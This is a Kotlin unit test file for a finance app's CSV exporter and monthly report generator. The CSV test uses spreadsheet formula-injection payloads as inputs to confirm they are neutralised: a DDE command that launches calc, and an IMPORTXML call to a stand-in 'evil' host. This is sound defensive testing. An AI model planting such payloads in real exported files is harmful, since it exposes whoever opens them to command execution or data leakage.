package com.cashflow.core.backup

import com.cashflow.core.model.Account
import com.cashflow.core.model.AccountType
import com.cashflow.core.model.BillingCycle
import com.cashflow.core.model.Budget
import com.cashflow.core.model.BudgetPeriodType
import com.cashflow.core.model.CategoryKind
import com.cashflow.core.model.ConfidenceLevel
import com.cashflow.core.model.FinancialTransaction
import com.cashflow.core.model.Subscription
import com.cashflow.core.model.SubscriptionStatus
import com.cashflow.core.model.TransactionCategory
import com.cashflow.core.model.TransactionDirection
import com.cashflow.core.model.TransactionSourceType
import com.cashflow.core.model.TransactionType
import com.cashflow.core.model.VerificationStatus
import com.cashflow.core.money.CurrencyCode
import com.google.common.truth.Truth.assertThat
import org.junit.Test
import java.time.LocalDate
import java.time.YearMonth

class BackupExportGeneratorsTest {

    @Test
    fun csvExporter_followsRfc4180AndNeutralizesFormulaInjectionPayloads() {
        val account = Account("acc_1", "HDFC, \"Primary\"", AccountType.SAVINGS, createdAtEpochMs = 1L, updatedAtEpochMs = 1L)
        val cat = TransactionCategory("cat_food", "Food & Dining", kind = CategoryKind.EXPENSE, iconKey = "food", colorToken = "food", createdAtEpochMs = 1L, updatedAtEpochMs = 1L)

        val malicious = listOf(
            txn("t1", "=CMD|' /C calc'!A0", "+SUM(A1:A2)", "Normal, \"quoted\"\nline", "-1+1"),
            txn("t2", "@IMPORTXML(\"http://evil\")", "   =HYPERLINK(\"x\")", "\tTAB_INJECT", "REF123"),
        )

        val csv = CsvTransactionExporter.export(
            transactions = malicious,
            accountsById = mapOf(account.id to account),
            categoriesById = mapOf(cat.id to cat),
        )

        // RFC 4180 CRLF line endings
        assertThat(csv).contains("\r\n")
        // Double quotes inside fields escaped as "" and wrapped in quotes
        assertThat(csv).contains("\"HDFC, \"\"Primary\"\"\"")
        // Formula injection prefixes neutralized with leading single quote
        assertThat(csv).contains("'=CMD|' /C calc'!A0")
        assertThat(csv).contains("'+SUM(A1:A2)")
        assertThat(csv).contains("'-1+1")
        assertThat(csv).contains("\"'@IMPORTXML(\"\"http://evil\"\")\"")
        assertThat(csv).contains("\"'   =HYPERLINK(\"\"x\"\")\"")
        assertThat(csv).contains("'\tTAB_INJECT")
        // Safe non-formula text left clean
        assertThat(csv).contains("REF123")
    }

    @Test
    fun monthlyReportGenerator_includesIncomeExpenseCategoriesSubscriptionsAndBudgets() {
        val catFood = TransactionCategory("cat_food", "Food & Dining", kind = CategoryKind.EXPENSE, iconKey = "food", colorToken = "food", createdAtEpochMs = 1L, updatedAtEpochMs = 1L)
        val txns = listOf(
            FinancialTransaction(
                id = "t_inc",
                amountMinor = 10_000_00L,
                currency = CurrencyCode.INR,
                transactionType = TransactionType.INCOME,
                direction = TransactionDirection.CREDIT,
                occurredAtEpochMs = 1L,
                localDate = "2026-12-01",
                accountId = "acc_1",
                sourceType = TransactionSourceType.MANUAL,
                confidenceLevel = ConfidenceLevel.HIGH,
                confidenceScore = 100,
                verificationStatus = VerificationStatus.MANUALLY_ENTERED,
                dedupFingerprint = "fp1",
                createdAtEpochMs = 1L,
                updatedAtEpochMs = 1L,
            ),
            FinancialTransaction(
                id = "t_exp",
                amountMinor = 2_500_00L,
                currency = CurrencyCode.INR,
                transactionType = TransactionType.EXPENSE,
                direction = TransactionDirection.DEBIT,
                occurredAtEpochMs = 2L,
                localDate = "2026-12-05",
                accountId = "acc_1",
                categoryId = "cat_food",
                sourceType = TransactionSourceType.MANUAL,
                confidenceLevel = ConfidenceLevel.HIGH,
                confidenceScore = 100,
                verificationStatus = VerificationStatus.MANUALLY_ENTERED,
                dedupFingerprint = "fp2",
                createdAtEpochMs = 1L,
                updatedAtEpochMs = 1L,
            ),
        )
        val sub = Subscription(
            id = "s1",
            name = "Netflix",
            amountMinor = 64_900L,
            billingCycle = BillingCycle.MONTHLY,
            status = SubscriptionStatus.ACTIVE,
            startDateLocal = "2026-01-01",
            nextDueDateLocal = "2026-12-20",
            createdAtEpochMs = 1L,
            updatedAtEpochMs = 1L,
        )
        val budget = Budget(
            id = "b1",
            name = "Food Monthly",
            categoryId = "cat_food",
            periodType = BudgetPeriodType.MONTHLY,
            limitAmountMinor = 300_000L,
            warningThresholdPct = 80,
            createdAtEpochMs = 1L,
            updatedAtEpochMs = 1L,
        )

        val report = MonthlyFinancialReportGenerator.generate(
            yearMonth = YearMonth.of(2026, 12),
            transactions = txns,
            categories = listOf(catFood),
            subscriptions = listOf(sub),
            budgets = listOf(budget),
            generatedDate = LocalDate.of(2026, 12, 31),
        )

        assertThat(report).contains("# CashFlow Monthly Financial Report — 2026-12")
        assertThat(report).contains("Total Income")
        assertThat(report).contains("75.00%")
        assertThat(report).contains("Food & Dining")
        assertThat(report).contains("Netflix")
        assertThat(report).contains("Food Monthly")
        assertThat(report).contains("APPROACHING_LIMIT")
    }

    private fun txn(
        id: String,
        merchant: String,
        description: String,
        upiVpa: String,
        reference: String,
    ) = FinancialTransaction(
        id = id,
        amountMinor = 12_345L,
        currency = CurrencyCode.INR,
        transactionType = TransactionType.EXPENSE,
        direction = TransactionDirection.DEBIT,
        occurredAtEpochMs = 100L,
        localDate = "2026-12-10",
        accountId = "acc_1",
        categoryId = "cat_food",
        rawMerchantText = merchant,
        recipientUpiVpa = upiVpa,
        description = description,
        referenceNumber = reference,
        sourceType = TransactionSourceType.MANUAL,
        confidenceLevel = ConfidenceLevel.HIGH,
        confidenceScore = 100,
        verificationStatus = VerificationStatus.MANUALLY_ENTERED,
        dedupFingerprint = "fp_$id",
        createdAtEpochMs = 1L,
        updatedAtEpochMs = 1L,
    )
}
